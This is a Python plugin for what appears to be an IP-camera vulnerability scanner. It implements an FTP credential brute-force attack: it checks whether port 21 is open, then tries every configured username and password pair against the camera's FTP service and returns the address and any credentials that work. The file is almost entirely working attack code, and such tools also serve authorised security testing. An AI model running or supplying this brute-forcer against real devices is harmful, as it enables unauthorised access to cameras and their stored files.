"""FTP Credential Brute Force for IP Cameras"""
import ftplib
import socket

from loguru import logger

from .base import POCTemplate


class FTPBruteForce(POCTemplate):

    def __init__(self, config):
        super().__init__(config)
        self.name = self.get_file_name(__file__)
        self.product = 'ipcamera'
        self.product_version = ''
        self.ref = ""
        self.level = POCTemplate.level.low
        self.desc = """
        FTP service brute force attack.
        Some IP cameras expose FTP for file storage.
        """

    def _check_ftp(self, ip, port, user, password, timeout=5):
        """Check FTP credentials"""
        try:
            ftp = ftplib.FTP()
            ftp.connect(ip, port, timeout=timeout)
            ftp.login(user, password)
            ftp.quit()
            return True
        except ftplib.error_perm:
            return False
        except Exception as e:
            logger.debug(f"FTP error: {e}")
            return False

    def verify(self, ip, port=21):
        # Check if port is open first
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((ip, port))
            sock.close()
            if result != 0:
                return None
        except:
            return None

        for user in self.config.users:
            for password in self.config.passwords:
                if self._check_ftp(ip, port, user, password):
                    return ip, str(port), self.product, str(user), str(password), self.name

        return None

    def exploit(self, results):
        # FTP doesn't have snapshots
        return 0


POCTemplate.register_poc(FTPBruteForce)
